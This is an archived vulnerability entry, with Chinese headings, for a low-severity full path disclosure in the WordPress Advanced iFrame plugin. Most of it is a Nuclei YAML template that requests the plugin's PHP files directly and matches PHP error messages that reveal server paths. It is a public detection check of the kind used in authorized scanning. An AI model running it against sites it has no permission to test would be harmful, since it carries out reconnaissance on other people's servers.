---
title: 'wp-advanced-iframe-fpd: WordPress Advanced iFrame - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Advanced iFrame
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-iframe-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Jp-qTIm7UxgIQeG-26piVV-gYsuTVQMlb5xPcRbAVte15MzC2mm3LD4okcnz1YwsXiJ5LnEaU8o5NKPm5q3rorzwLwoCRiOiEhRE5hZzpFUbLpsKfPNnHw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-iframe-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20908067383
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# wp-advanced-iframe-fpd: WordPress Advanced iFrame - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jp-qTIm7UxgIQeG-26piVV-gYsuTVQMlb5xPcRbAVte15MzC2mm3LD4okcnz1YwsXiJ5LnEaU8o5NKPm5q3rorzwLwoCRiOiEhRE5hZzpFUbLpsKfPNnHw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Advanced iFrame
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Advanced iFrame plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-advanced-iframe-fpd

info:
  name: WordPress Advanced iFrame - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Advanced iFrame plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/advanced-iframe/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/advanced-iframe/"
  tags: wp,wordpress,wp-plugin,fpd,advanced-iframe,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/advanced-iframe/advanced-iframe.php"
      - "{{BaseURL}}/wp-content/plugins/advanced-iframe/advanced-iframe-admin-page.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
          - 'contains(body, "advanced-iframe")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 490a00463044022046a0eeb8812fd43df13605b93193dbc9e0baee159e1a8f0a02fac796e3ab2aa2022041e01ed6983676c6430f7cf4f9c50fa0e59d4869f44ef734c6bb9eb9ccc0996a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-advanced-iframe-fpd-wordpress-advanced-iframe-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-advanced-iframe-fpd-wordpress-advanced-iframe-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-iframe-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20908067383
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
